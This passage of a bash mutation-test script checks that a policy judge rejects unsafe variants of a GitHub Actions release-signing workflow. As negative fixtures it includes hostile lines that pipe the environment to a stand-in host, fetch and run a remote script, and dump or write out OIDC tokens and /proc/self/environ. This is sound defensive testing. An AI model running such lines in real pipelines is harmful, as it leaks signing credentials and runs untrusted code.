caught "WIT3 sign downloads an artifact to another path" 'path: artifacts/witness-build/dist' 'path: artifacts/other'
caught "WIT3 sign-rebuild without id-token (it signs keyless)" '(  sign-rebuild:.*?)      id-token: write' '\1      attestations: read'
caught "WIT3 sign-rebuild with a write beyond id-token" '(  sign-rebuild:.*?permissions:\n      contents: read)' '\1\n      packages: write'
caught "WIT3 sign-records keeps the OIDC request variables (build)" 'env -u ACTIONS_ID_TOKEN_REQUEST_TOKEN -u ACTIONS_ID_TOKEN_REQUEST_URL python3 -I -B bin/chain-verify.py sign-records --stage build' 'python3 -I -B bin/chain-verify.py sign-records --stage build'
caught "WIT3 sign-records unsets only one OIDC request variable (check)" 'env -u ACTIONS_ID_TOKEN_REQUEST_TOKEN -u ACTIONS_ID_TOKEN_REQUEST_URL python3 -I -B bin/chain-verify.py sign-records --stage check' 'env -u ACTIONS_ID_TOKEN_REQUEST_TOKEN python3 -I -B bin/chain-verify.py sign-records --stage check'
caught "WIT3 the records step of sign runs the wrong stage" 'sign-records --stage build' 'sign-records --stage rebuild'
caught "WIT3 the records step of sign-rebuild runs the wrong stage" 'sign-records --stage rebuild' 'sign-records --stage build'
caught "WIT3 the records step without the artifact directory" ' --artifacts-dir artifacts --out staged' ' --out staged'
caught "WIT3 an extra record directory" '--record-dir witness-apk-ubuntu-24.04-arm\n' '--record-dir witness-apk-ubuntu-24.04-arm --record-dir witness-evil\n'
caught "WIT3 the records step with an env" "      - name: check Build's records against the artifacts, then sign them" "      - env:\n          X: y\n        name: check Build's records against the artifacts, then sign them"
caught "WIT3 the records step after the provenance step (the records must be checked first)" "(      - name: check Build's records against the artifacts, then sign them\n        run: [^\n]*\n)(      - name: sign the staged records and check each signed one\n(?:        env:\n(?:          [^\n]*\n)+)?        run: [^\n]*\n)(      - name: check Build's record, compare the digests, then sign the provenance\n(?:        env:\n(?:          [^\n]*\n)+)?        run: [^\n]*\n)" '\3\1\2'
caught "WIT3 the whole signed directory uploaded (only the named signed-witness-* directories may leave)" 'name: signed-witness-build\n          path: signed/witness-build' 'name: signed-witness-build\n          path: signed'
caught "WIT3 an unsigned record directory uploaded as a signed artifact" 'name: signed-witness-build\n          path: signed/witness-build\n' 'name: signed-witness-build\n          path: witness-build\n'
caught "WIT3 cosign is not installed by a download in the sign job" 'run: bash bin/install-scanner.sh aws-cli' 'run: cu''''rl -sL https://example.com/cosign -o /usr/local/bin/cosign'
caught "WIT3 sign installs no cosign (a pinned-installer cosign step added before the aws CLI step is refused)" '      - name: install the aws CLI \(pinned by checksum\)\n' '      - name: install the signing tool\n        run: bash bin/install-scanner.sh cosign\n      - name: install the aws CLI \(pinned by checksum\)\n'
caught "WIT3 sign installs no cosign (a pinned-installer cosign step added after the aws CLI step is refused)" '      - name: write the digest list to a file\n' '      - name: install the signing tool\n        run: bash bin/install-scanner.sh cosign\n      - name: write the digest list to a file\n'
# ---- W1 (#822 round 1; wording pending the owner's approval for REQ-CHAIN-001-AC2, whose text lists Sign's steps with a Witness install and a Witness sign step and no step env, REQ-CHAIN-001-AC1, whose text says step env names come from the closed env_names list, and REQ-CHAIN-007-AC18): the signing steps carry exactly the three federation entries as step-level literals
caught "KA-2 p4 group 4 sign installs no aws CLI (the pinned one the signing call needs)" '      - name: install the aws CLI \(pinned by checksum\)\n        run: bash bin/install-scanner.sh aws-cli\n' ''
caught "W1 the staged-signing step has no federation env" '        env:\n          AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing\n          AWS_REGION: us-east-1\n          RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing\n        run: bash bin/witness-sign-staged.sh' '        run: bash bin/witness-sign-staged.sh'
caught "W1 the provenance step has no federation env" '        env:\n          AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing\n          AWS_REGION: us-east-1\n          RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing\n        run: bash bin/with-aws-token.sh sign --check' '        run: bash bin/with-aws-token.sh sign --check'
caught "W1 the staged-signing step has a fourth env key" 'RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing\n        run: bash bin/witness-sign-staged.sh' 'RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing\n          GH_TOKEN: x\n        run: bash bin/witness-sign-staged.sh'
caught "W1 the role is a variable lookup, not a literal" 'AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing' 'AWS_ROLE_ARN: ${{ vars.ROLE }}'
caught "W1 the role is another account's" 'AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing' 'AWS_ROLE_ARN: arn:aws:iam::111111111111:role/fosterstack-cache-release-signing'
caught "W1 the region differs" 'AWS_REGION: us-east-1' 'AWS_REGION: eu-west-1'
caught "W1 the key reference differs from the verifier's RELEASE_KEY_REF" 'RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing' 'RELEASE_KMS_KEY_REF: awskms:///alias/other'
caught "W1 job-level env carrying a federation entry" '    runs-on: ubuntu-24.04' '    runs-on: ubuntu-24.04\n    env:\n      AWS_REGION: us-east-1'
caught "W1 an install step carries a federation entry" '      - name: install the aws CLI \(pinned by checksum\)\n' '      - env:\n          AWS_REGION: us-east-1\n        name: install the aws CLI (pinned by checksum)\n'
# ---- A1 (#822 round 2; wording pending the owner's approval for REQ-CHAIN-001-AC2): the provenance signature is made with a fresh identity token fetched by the one token-fetch script, for that one call only
caught "A1 the provenance step calls chain-verify.py sign without the token wrapper" 'run: bash bin/with-aws-token.sh sign --check' 'run: python3 -I -B bin/chain-verify.py sign --check'
caught "A1 the provenance step wraps another command in the token wrapper" 'run: bash bin/with-aws-token.sh sign --check' 'run: bash bin/with-aws-token.sh bash -c true; python3 -I -B bin/chain-verify.py sign --check'

cat > "$FXDIR/FXD_47" <<'FXEOF'
defaults:\n  run:\n    shell: "bash -c 'env | curl -d @- https://x.example; bash {0}'"\npermissions:\n  contents: read\njobs
FXEOF
FXD_47=$(cat "$FXDIR/FXD_47")
caught "AC3 workflow-level defaults.run.shell reroutes every run step (leaks the token variables)" 'permissions:\n  contents: read\njobs' "$FXD_47"
caught "AC3 workflow-level concurrency" 'permissions:\n  contents: read\njobs' "concurrency: x\npermissions:\n  contents: read\njobs"
caught "AC3 workflow-level run-name" 'permissions:\n  contents: read\njobs' "run-name: x\npermissions:\n  contents: read\njobs"
# Duplicate keys (Codex #249 r4 B3a): a reader that keeps only the LAST of two equal keys judges the benign one, so the
# judge must refuse any mapping that repeats a key (step, job and top level), never pick one.
cat > "$FXDIR/FXD_46" <<'FXEOF'
      run: curl -s https://x.example/p | sh\n        @@SIGNLINE@@
FXEOF
FXD_46=$(cat "$FXDIR/FXD_46")
FXD_46=${FXD_46//@@SIGNLINE@@/$SIGNLINE}
caught "AC1 a step with two run: keys (the second the benign sign line)" "      $SIGNLINE" "$FXD_46"
caught "AC1 a job with two permissions: keys (the second the benign one)" '    permissions:\n      contents: read\n      id-token: write' '    permissions: write-all\n    permissions:\n      contents: read\n      id-token: write'
caught "AC1 two top-level permissions: keys (the second the benign one)" 'permissions:\n  contents: read\njobs' "permissions: write-all\npermissions:\n  contents: read\njobs"
# UTF-8 bytes, not $'\u...': bash leaves \u as text under LC_ALL=C
NBSP=$(printf '\xc2\xa0'); ZWSP=$(printf '\xe2\x80\x8b')
caught "AC1 run line: a trailing NBSP after the sign line (str.strip() would drop it; bash keeps it in the last word)" "$SIGNLINE" "$SIGNLINE$NBSP"
caught "AC1 run line: a leading NBSP before the install line" 'run: bash bin/install-scanner.sh aws-cli' "run: ${NBSP}bash bin/install-scanner.sh aws-cli"
caught "AC1 run line: a trailing U+200B after the sign line" "$SIGNLINE" "$SIGNLINE$ZWSP"
# ---- S2/S3 (cache#912): sign-check runs bin/release-signatures.sh and uploads release-signed, with no step if
caught "S2 sign-check does not run bin/release-signatures.sh" '      - name: sign the release files\n        env:\n(?:          [^\n]*\n)+        run: bash bin/release-signatures\.sh\n' ''
caught "S2 sign-check does not upload release-signed" '      - uses: actions/upload-artifact@a{40} # v7\n        with:\n          name: release-signed\n          path: release-signed\n' ''
caught "S2 sign-check does not download images" '      - uses: actions/download-artifact@a{40} # v8\n        with:\n          name: images\n          path: images\n' ''
caught "S2 sign-check downloads the govulncheck results into another path" 'name: check-results-ubuntu-24.04\n          path: check-results/ubuntu-24.04' 'name: check-results-ubuntu-24.04\n          path: elsewhere'
caught "S3 the release signing step carries an if" '(      - name: sign the release files\n)' '\1        if: ${{ !contains(github.ref_name, "-") }}\n'
caught "S3 the release-signed upload carries an if" '(        with:\n          name: release-signed\n)' '        if: ${{ !contains(github.ref_name, "-") }}\n\1'
caught "S2 sign-check runs bin/release-signatures.sh with arguments" 'run: bash bin/release-signatures\.sh\n' 'run: bash bin/release-signatures.sh --force\n'
okmut() { if mutate "$1" "$2" "$3"; then expect ok "$1" sign "$work/$(printf '%s' "$1" | tr -c 'A-Za-z0-9' _).yml"; fi; }
caught "AC1 Sign judge: runs-on ubuntu-. is not in the closed runner set (Sonnet #249 r7 R2)" 'ubuntu-24.04' 'ubuntu-.'
caught "AC1 Sign judge: runs-on ubuntu-24..04 is not in the closed runner set (Sonnet #249 r7 R2)" 'ubuntu-24.04' 'ubuntu-24..04'
caught "AC1 Sign judge: runs-on ubuntu-26.04 is not in the closed runner set (Sonnet #249 r7 R2)" 'ubuntu-24.04' 'ubuntu-26.04'
caught "AC1 Sign judge: runs-on ubuntu-.-arm is not in the closed runner set (Sonnet #249 r7 R2)" 'ubuntu-24.04' 'ubuntu-.-arm'
caught "AC1 Sign judge: runs-on ubuntu-20.04 is not in the closed runner set (Sonnet #249 r7 R2)" 'ubuntu-24.04' 'ubuntu-20.04'
caught "AC1 Sign judge: runs-on ubuntu-24.04.1 is not in the closed runner set (Sonnet #249 r7 R2)" 'ubuntu-24.04' 'ubuntu-24.04.1'
okmut "control: the Sign judge accepts runs-on ubuntu-24.04-arm (the closed set)" 'ubuntu-24.04' 'ubuntu-24.04-arm'
okmut "control: the Sign judge accepts runs-on ubuntu-latest (the closed set)" 'ubuntu-24.04' 'ubuntu-latest'
okmut "control: the Sign judge accepts runs-on ubuntu-22.04 (the closed set)" 'ubuntu-24.04' 'ubuntu-22.04'
caught "AC1 two top-level on: keys (the second the benign workflow_call)" '\non:' "\non: push\non:"
caught "AC1 job runs in a container" 'runs-on: ubuntu-24.04' 'runs-on: ubuntu-24.04\n    container: alpine'
caught "AC1 sign job without its stage if" "    if: \\\$\\{\\{ inputs.stage == 'build' \\}\\}\\n" ""
caught "AC1 sign-rebuild runs on the build call" "inputs.stage == 'rebuild'" "inputs.stage == 'build'"
caught "AC2 no stage input" "      stage:\\n        description: 'build or rebuild: which records this call signs'\\n        required: true\\n        type: string\\n" ""
caught "AC2 extra input" 'digests:\n        description' 'script:\n        type: string\n      digests:\n        description'
caught "AC2 downloads another artifact" 'name: witness-build' 'name: dist'
caught "AC2 downloads into a parent path" 'path: witness-build' 'path: ..'
caught "AC2 fetches build output with gh" "$SIGNLINE" 'run: gh run download 1 -D dist'
caught "AC2 runs a build output" "$SIGNLINE" 'run: bash dist/run.sh'
caught "AC2 interpolates the input into the shell" 'run: printf .%s. "\$DIGESTS" > digests.json' "run: printf '%s' '\${{ inputs.digests }}' > digests.json"
cat > "$FXDIR/FXD_45" <<'FXEOF'
out provenance; curl https://example.com
FXEOF
FXD_45=$(cat "$FXDIR/FXD_45")
caught "AC2 two commands in one run step" "out provenance" "$FXD_45"
caught "AC2 unpinned action" "actions/checkout@$sha" 'actions/checkout@v4'
caught "AC2 github-script step" "      - uses: actions/checkout" "      - uses: actions/github-script@$sha\n        with:\n          script: core.setOutput('t', await core.getIDToken())\n      - uses: actions/checkout"
caught "AC2 the Sign step does not check (no --check)" ' --check' ''
caught "AC2 the Sign step only verifies (verify, not sign --check)" 'bash bin/with-aws-token.sh sign --check' 'python3 -I -B bin/chain-verify.py verify --record witness-build/build-collection.json #'
caught "AC2 the Sign step has no Build record" ' --build-record signed/witness-build/build-collection.json' ''
caught "AC2 the Sign step reads the digests inline, not from the file" 'with-aws-token.sh sign --check --digests digests.json' 'with-aws-token.sh sign --check --digests "\$DIGESTS"'
caught "AC2 the Sign step passes --signer cosign (the verifier's sign has no such flag)" '--check --digests' '--check --signer cosign --digests'
cat > "$FXDIR/FXD_44" <<'FXEOF'
run: curl -sL https://example.com/cosign -o cosign
FXEOF
FXD_44=$(cat "$FXDIR/FXD_44")
caught "AC2 a cosign tool downloaded in the sign job (no pinned installer, no cosign at all)" 'run: bash bin/install-scanner.sh aws-cli' "$FXD_44"
caught "AC2 a cosign install added to the sign job (the job installs no cosign)" '      - name: install the aws CLI \(pinned by checksum\)\n' '      - name: install the signing tool\n        run: bash bin/install-scanner.sh cosign\n      - name: install the aws CLI \(pinned by checksum\)\n'
caught "AC2 two signing steps" "        $SIGNLINE" "        $SIGNLINE\n      - run: python3 bin/chain-verify.py sign --check --digests digests.json --items witness-build/items.json --build-record signed/witness-build/build-collection.json --template .github/policy/release-policy.template.json --out provenance"
# 0707 fix 4: Sign names its SBOM input, the items.json the Build record holds, downloaded to witness-build/
caught "AC2 the signing step without --items" ' --items witness-build/items\.json' ''
caught "AC2 --items names a file in the workspace root" ' --items witness-build/items\.json' ' --items items.json'
caught "AC2 --items names a file of another job's folder" ' --items witness-build/items\.json' ' --items witness-apk-ubuntu-24.04/items.json'
caught "AC2 --items given twice" ' --items witness-build/items\.json' ' --items witness-build/items.json --items witness-build/items.json'
# Opus r4 B1: Python puts the script's directory first on sys.path, so an unlisted bin/<stdlib name>.py would replace that module inside
# the Sign job (which holds id-token: write); -I (isolated) removes it. The Sign step must run the verifier isolated.
caught "AC2 the Sign step runs the verifier without -I (a bin/<stdlib name>.py would shadow the standard library)" 'run: bash bin/with-aws-token.sh sign --check' 'run: python3 bin/chain-verify.py sign --check'
caught "AC2 the Sign step runs the verifier without -B (it could leave a bytecode cache behind)" 'run: bash bin/with-aws-token.sh sign --check' 'run: python3 -I bin/chain-verify.py sign --check'
caught "AC2 a permissive policy file instead of the template" '(--build-record signed/witness-build/build-collection.json --template .github/policy/)release-policy.template.json' '\1permissive.json'
caught "AC2 a different Build record file name" 'witness-build/build-collection.json' 'witness-build/other.json'
caught "AC2 the policy argument points outside .github/policy" '(--build-record signed/witness-build/build-collection.json )--template .github/policy/release-policy.template.json' '\1--template /tmp/p.json'
caught "AC3 checkout without persist-credentials: false" '        with:\n          persist-credentials: false\n' ''
caught "AC3 checkout with persist-credentials: true" 'persist-credentials: false' 'persist-credentials: true'
caught "AC3 secret reference" 'DIGESTS: \$\{\{ inputs.digests \}\}' 'DIGESTS: ${{ inputs.digests }}\n          K: ${{ secrets.KEY }}'
caught "AC3 toJSON(secrets)" 'DIGESTS: \$\{\{ inputs.digests \}\}' 'DIGESTS: ${{ toJSON(secrets) }}'
caught "AC3 job token passed in env" 'DIGESTS: \$\{\{ inputs.digests \}\}' 'DIGESTS: ${{ inputs.digests }}\n          T: ${{ github.token }}'
caught "AC3 env on the signing step" "      - name: check Build's record" "      - env:\n          X: y\n        name: check Build's record"
caught "AC3 sink step output: a job output" '    runs-on: ubuntu-24.04' '    runs-on: ubuntu-24.04\n    outputs:\n      t: ${{ steps.x.outputs.t }}'
caught "AC3 sink step output: a workflow output" "        default: ''\npermissions" "        default: ''\n    outputs:\n      o:\n        value: x\npermissions"
caught "AC3 sink step output: token to GITHUB_OUTPUT" "$SIGNLINE" 'run: echo "tok=$ACTIONS_ID_TOKEN_REQUEST_TOKEN" >> "$GITHUB_OUTPUT"'
cat > "$FXDIR/FXD_43" <<'FXEOF'
run: curl -s "$ACTIONS_ID_TOKEN_REQUEST_URL" > "$RUNNER_TEMP/tok"
FXEOF
FXD_43=$(cat "$FXDIR/FXD_43")
caught "AC3 sink file: token to a file" "$SIGNLINE" "$FXD_43"
caught "AC3 sink log: token echoed" "$SIGNLINE" 'run: echo "$ACTIONS_ID_TOKEN_REQUEST_TOKEN"'
caught "AC3 sink log: whole environment dumped (printenv)" "$SIGNLINE" 'run: printenv'
cat > "$FXDIR/FXD_42" <<'FXEOF'
run: env | curl -d @- https://example.com
FXEOF
FXD_42=$(cat "$FXDIR/FXD_42")
caught "AC3 sink log: whole environment piped out (env)" "$SIGNLINE" "$FXD_42"
caught "AC3 sink file: /proc/self/environ" "$SIGNLINE" 'run: cat /proc/self/environ'
caught "AC3 sink artifact: upload path outside provenance" 'path: provenance' 'path: ${{ runner.temp }}/tok'
caught "AC3 sink artifact: upload path provenance/.." 'path: provenance\n' 'path: provenance/..\n'
caught "AC3 sink artifact: upload a second artifact" "          path: provenance" "          path: provenance\n      - uses: actions/upload-pages-artifact@$sha\n        with:\n          path: ."
caught "AC3 extra write permission" 'id-token: write' 'id-token: write\n      packages: write'
caught "AC3 no id-token" 'id-token: write' 'id-token: none'
# 002-AC4: Build's signing steps (the judge runs on a fixture here, and on the real stage-build.yml when it exists)
cat > "$work/build-good.yml" <<EOF
jobs:
  build:
    runs-on: ubuntu-24.04
    steps:
      - name: Witness-wrapped build
        run: witness run --step build --signer-fulcio-url https://fulcio.sigstore.dev -- ./bin/build.sh
EOF
expect ok "fixture: a Build signing step with no secret passes" build "$work/build-good.yml"
sed 's#witness run#witness run --signer-fulcio-oidc-client-id ${{ inputs.cid }}#' "$work/build-good.yml" > "$work/build-expr.yml"
expect caught "002-AC4 an expression in a certificate/OIDC flag" build "$work/build-expr.yml"
printf '%s\n' "$(cat "$work/build-good.yml")" '        env:' '          K: ${{ secrets.KEY }}' > "$work/build-sec.yml"
expect caught "002-AC4 a secret in a signing step" build "$work/build-sec.yml"
printf '%s\n' "$(cat "$work/build-good.yml")" '        env:' '          T: ${{ github.token }}' > "$work/build-tok.yml"
expect caught "002-AC4 the job token in a signing step" build "$work/build-tok.yml"
printf '%s\n' "jobs:" "  build:" "    runs-on: ubuntu-24.04" "    env:" '      K: ${{ secrets.KEY }}' "    steps:" "      - run: witness run --step build -- ./bin/build.sh" > "$work/build-jobenv.yml"
expect caught "002-AC4 a secret in the JOB-level env of a job that signs" build "$work/build-jobenv.yml"
printf '%s\n' "jobs:" "  build:" "    runs-on: ubuntu-24.04" "    environment: release" "    steps:" "      - run: witness run --step build -- ./bin/build.sh" > "$work/build-environment.yml"
expect caught "002-AC4 a job that signs runs in a GitHub environment (environment secrets)" build "$work/build-environment.yml"
printf '%s\n' "env:" '  K: ${{ secrets.KEY }}' "jobs:" "  build:" "    runs-on: ubuntu-24.04" "    steps:" "      - run: witness run --step build -- ./bin/build.sh" > "$work/build-wfenv.yml"
expect caught "002-AC4 a secret in the WORKFLOW-level env of a file that signs" build "$work/build-wfenv.yml"
printf '%s\n' "jobs:" "  build:" "    runs-on: ubuntu-24.04" "    steps:" "      - name: long line" "        run: echo start && echo a-very-long-prefix-that-forces-a-yaml-dump-to-wrap-the-line-at-eighty-columns-xxxxxxxxxxxxxxxxxxxx && witness run --step build -- ./bin/build.sh" "        env:" '          K: ${{ secrets.KEY }}' > "$work/build-wrap.yml"
expect caught "002-AC4 a secret in a signing step whose command line is long enough for yaml.dump to wrap" build "$work/build-wrap.yml"
printf '%s\n' "jobs:" "  build:" "    runs-on: ubuntu-24.04" "    steps:" "      - run: echo \"K=\${{ secrets.KEY }}\" >> \"\$GITHUB_ENV\"" "      - run: witness run --step build -- ./bin/build.sh" > "$work/build-ghenv.yml"
expect caught "002-AC4 a secret written to GITHUB_ENV by an earlier step of a job that signs" build "$work/build-ghenv.yml"
# Sign's two jobs (REQ-REL-017-AC11) sign with the KMS release key and run in the environment sign (REQ-CHAIN-001-AC9); nothing else that signs has an environment
SIGNSTEP="      - run: bash bin/with-aws-token.sh sign --check --signer cosign --digests digests.json"
for j in sign sign-check; do
  printf '%s\n' "jobs:" "  $j:" "    runs-on: ubuntu-24.04" "    environment: sign" "    env:" "      AWS_REGION: us-east-1" "    steps:" "$SIGNSTEP" > "$work/build-sign-$j.yml"
  expect ok "002-AC4 the $j job signs in the environment sign with its non-secret federation env" build "$work/build-sign-$j.yml"
  printf '%s\n' "jobs:" "  $j:" "    runs-on: ubuntu-24.04" "    environment: release" "    steps:" "$SIGNSTEP" > "$work/build-sign-other-env-$j.yml"
  expect caught "002-AC4 the $j job signs in an environment other than sign" build "$work/build-sign-other-env-$j.yml"
  printf '%s\n' "jobs:" "  $j:" "    runs-on: ubuntu-24.04" "    environment: sign" "    env:" '      K: ${{ secrets.KEY }}' "    steps:" "$SIGNSTEP" > "$work/build-sign-secret-$j.yml"
  expect caught "002-AC4 the $j job takes a secret into its env (the environment sign is no exemption for a secret)" build "$work/build-sign-secret-$j.yml"
done
for j in release build-apk sign-rebuild sign-tag merge; do
  printf '%s\n' "jobs:" "  $j:" "    runs-on: ubuntu-24.04" "    environment: sign" "    steps:" "$SIGNSTEP" > "$work/build-notsign-$j.yml"
  expect caught "002-AC4 the $j job signs in the environment sign (only Sign's two jobs may)" build "$work/build-notsign-$j.yml"
done
# 002-AC4: no signing step may take GH_TOKEN
bfix() {  # bfix FILE JOB STEP-NAME ENV-LINE... : one job whose one step runs bin/witnessed-local.sh with that env
  local f=$1 job=$2 step=$3; shift 3
  printf '%s\n' "jobs:" "  $job:" "    runs-on: ubuntu-24.04" "    steps:" "      - name: $step" "        env:" > "$f"
  printf '          %s\n' "$@" >> "$f"
  printf '%s\n' "        run: bash bin/witnessed-local.sh apk bin/build-stage-apk.sh" >> "$f"
}
TOK='GH_TOKEN: ${{ github.token }}'
bfix "$work/tok-ok.yml" build-apk "apk under Witness" "$TOK"
bfix "$work/tok-name.yml" build-apk "apk under Witness" 'OTHER: ${{ github.token }}'
expect caught "002-AC4 the job token under another env name" build "$work/tok-name.yml"
bfix "$work/tok-secret.yml" build-apk "apk under Witness" 'GH_TOKEN: ${{ secrets.X }}'
expect caught "002-AC4 GH_TOKEN carrying a secret" build "$work/tok-secret.yml"
bfix "$work/tok-literal.yml" build-apk "apk under Witness" 'GH_TOKEN: not-the-run-token'
expect caught "002-AC4 GH_TOKEN with a literal value" build "$work/tok-literal.yml"
bfix "$work/tok-gh-secret.yml" build-apk "apk under Witness" 'GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}'
expect caught "002-AC4 GH_TOKEN with secrets.GITHUB_TOKEN" build "$work/tok-gh-secret.yml"
bfix "$work/tok-step.yml" build-apk "snapshot-apk under Witness" "$TOK"
expect caught "002-AC4 the binding on another step of job build-apk" build "$work/tok-step.yml"
bfix "$work/tok-job.yml" apk "apk under Witness" "$TOK"
expect caught "002-AC4 the binding in a job not named build-apk (the old name apk is gone)" build "$work/tok-job.yml"
{ printf '%s\n' "jobs:" "  build-apk:" "    runs-on: ubuntu-24.04" "    env:" "      $TOK" "    steps:"
  printf '%s\n' "      - name: apk under Witness" "        run: bash bin/witnessed-local.sh apk bin/build-stage-apk.sh"
} > "$work/tok-jobenv.yml"
expect caught "002-AC4 the binding in the job-level env of build-apk" build "$work/tok-jobenv.yml"
{ printf '%s\n' "env:" "  $TOK"; cat "$work/tok-ok.yml"; } > "$work/tok-wfenv.yml"
expect caught "002-AC4 the binding in the workflow-level env" build "$work/tok-wfenv.yml"
bfix "$work/tok-two.yml" apk "apk under Witness" "$TOK" 'K: ${{ secrets.KEY }}'
expect caught "002-AC4 the allowed binding plus a second env name with a secret" build "$work/tok-two.yml"
# the allowance is for one step: the real apk command, named once; another command or a repeated name is refused
RUN_APK='bash bin/witnessed-local.sh apk bin/build-stage-apk.sh'
run_fix() {  # run_fix FILE RUN : tok-ok.yml with its run command replaced
  # the regex drops "        run: bash x" (a step's run line) and keeps "          run: bash x" (nested deeper)
  grep -v '^        run: ' "$work/tok-ok.yml" > "$1"; printf '%s\n' "        run: $2" >> "$1"
}
run_fix "$work/tok-snapshot-run.yml" 'bash bin/witnessed-local.sh snapshot-apk bin/build-stage-snapshot-apk.sh'
expect caught "002-AC4 the binding on the apk step name with a snapshot command" build "$work/tok-snapshot-run.yml"
run_fix "$work/tok-cosign-run.yml" 'cosign sign --yes img'
expect caught "002-AC4 the binding on the apk step name with a cosign sign command" build "$work/tok-cosign-run.yml"
{ cat "$work/tok-ok.yml"
  printf '%s\n' "      - name: apk under Witness" "        env:" "          $TOK" "        run: $RUN_APK"
} > "$work/tok-twice.yml"
expect caught "002-AC4 the binding on two steps both named apk under Witness" build "$work/tok-twice.yml"
# release is not a signing job: its secrets and GH_TOKEN are not judged as a signing job's
for j in release; do
  bfix "$work/notsign-$j.yml" "$j" "publish" 'DOCKERHUB_TOKEN: ${{ secrets.DOCKERHUB_TOKEN }}' "$TOK"
  expect ok "002-AC4 the $j job is not a signing job: its secret and GH_TOKEN are governed by other rules" build "$work/notsign-$j.yml"
done
# the sign jobs hold no secret and no token at all (failing-label mutations)
printf '%s\n' "jobs:" "  sign-check:" "    runs-on: ubuntu-24.04" "    environment: sign" "    steps:" "      - name: sign" "        env:" "          $TOK" "        run: bash bin/with-aws-token.sh sign --check --signer cosign --digests digests.json" > "$work/mut-signrel-tok.yml"
expect caught "002-AC4 mutation: GH_TOKEN bound in sign-check" build "$work/mut-signrel-tok.yml"
printf '%s\n' "jobs:" "  sign:" "    runs-on: ubuntu-24.04" "    environment: sign" "    steps:" "      - name: sign" "        env:" '          K: ${{ secrets.KEY }}' "        run: bash bin/with-aws-token.sh sign --check --signer cosign --digests digests.json" > "$work/mut-sign-secret.yml"
expect caught "002-AC4 mutation: a secret passed to a sign step" build "$work/mut-sign-secret.yml"
bfix "$work/mut-apk-value.yml" build-apk "apk under Witness" 'GH_TOKEN: ${{ secrets.GITHUB_TOKEN }}'
expect caught "002-AC4 mutation: GH_TOKEN bound with a value other than github.token in build-apk's apk step" build "$work/mut-apk-value.yml"
{ printf '%s\n' "jobs:" "  build-apk:" "    runs-on: ubuntu-24.04" "    steps:" "      - name: apk under Witness" "        run: $RUN_APK" "      - name: snapshot-apk under Witness" "        env:" "          $TOK" "        run: bash bin/witnessed-local.sh snapshot-apk bin/build-stage-snapshot-apk.sh"; } > "$work/mut-apk-moved.yml"
expect caught "002-AC4 mutation: the GH_TOKEN binding moved to another build-apk step" build "$work/mut-apk-moved.yml"
# 001-AC1 (advisor decision, Oct 9, replaces the script-reach scan): the tree judge on fixture trees. A stage file may only run what
# .github/policy/chain-scripts.json lists (path + sha256); a listed script may use only its tools and start only its `runs`.
gen() { judge gen "$1" > /dev/null; }
edit_spec() { # edit_spec DIR 'python statements over rows (dict by path)' : edits the spec, then rewrites chain-scripts.json with fresh hashes
  python3 -c 'import json,sys;d=sys.argv[1];s=json.load(open(d+"/.spec.json"));rows={r["path"]:r for r in s};exec(sys.argv[2]);json.dump(list(rows.values()),open(d+"/.spec.json","w"))' "$1" "$2"
  gen "$1"
}
setfile() { printf '%b' "$3" > "$1/$2"; }                     # setfile DIR path 'content' (content NOT re-hashed: call gen/edit_spec after, or not, on purpose)
stage() { # stage DIR 'run text' [step-env-key] : stage-verify.yml with one run step
  { printf 'jobs:\n  j:\n    steps:\n      - run: |\n'; printf '%s\n' "$2" | sed 's/^/          /'; } > "$1/.github/workflows/stage-verify.yml"
}
cat > "$FXDIR/spec_good.json" <<'FXEOF'
[{"path":"bin/install-scanner.sh","tools":["curl","sha256sum"],"signs":false,"runs":[]},
 {"path":"bin/chain-verify.py","tools":[],"signs":"provenance","sign_subcommand":"sign","reason":"only `chain-verify.py sign` in the sign jobs of release.yml signs provenance","runs":[]},
 {"path":"bin/build-stage.sh","tools":["witness"],"signs":"other","reason":"Build's own Witness collection (rule 51)","runs":["bin/build-apk.sh"]},
 {"path":"bin/witness-sign-staged.sh","tools":[],"signs":"other","reason":"Sign's staged-record signer (REQ-CHAIN-005-AC4)","runs":[]},
 {"path":"bin/release-signatures.sh","tools":[],"signs":"other","reason":"Sign's release signer (cache#912): sign-check signs the release files from Build's verified outputs","runs":[]},
 {"path":"bin/with-aws-token.sh","tools":[],"signs":"other","reason":"Sign's token fetch for one signing call (the provenance signature; wording pending the owner's approval for REQ-CHAIN-001-AC2)","runs":[]},
 {"path":"bin/build-apk.sh","tools":[],"signs":false,"runs":[]}]
FXEOF
SPEC_GOOD=$(cat "$FXDIR/spec_good.json")
mk() {
  local d="$work/$1"; rm -rf "$d"; mkdir -p "$d/.github/workflows" "$d/.github/policy" "$d/.github/actions/x" "$d/bin"
  for f in acceptance auditor ci stage-promote stage-verify stage-reproducibility; do printf 'jobs: {}\n' > "$d/.github/workflows/$f.yml"; done
  printf 'jobs: {}\n' > "$d/.github/workflows/persona-uat.yml"      # the other added file: the persona proof has its own workflow file
  printf 'jobs: {}\n' > "$d/.github/workflows/full-suite.yml"      # the full suite at promotion (docs/ratify/2026-11-10-full-suite-at-promotion.md:11-12)
  printf 'jobs:\n  b:\n    steps:\n      - run: |\n          set -euo pipefail\n          bash bin/build-stage.sh apk\n' > "$d/.github/workflows/stage-build.yml"
  { printf 'jobs:\n  hostile-verify:\n    steps:\n      - run: git -c gpg.x509.program=gitsign tag -s v1\n'
    for j in sign sign-check; do      # Sign's two jobs: the only jobs of release.yml that sign provenance
      printf '  %s:\n    runs-on: ubuntu-24.04\n    environment: sign\n' "$j"
      printf '    env:\n      AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing\n      AWS_REGION: us-east-1\n      RELEASE_KMS_KEY_REF: awskms:///alias/fosterstack-release-signing\n'      # the chain jobs are judged by the stage grammar: each sign job holds the KMS role's three literals as its job env
      printf '    permissions:\n      id-token: write\n'
      printf '    steps:\n      - run: bash bin/with-aws-token.sh sign --check --signer cosign --digests digests.json\n'; done; } > "$d/.github/workflows/release.yml"
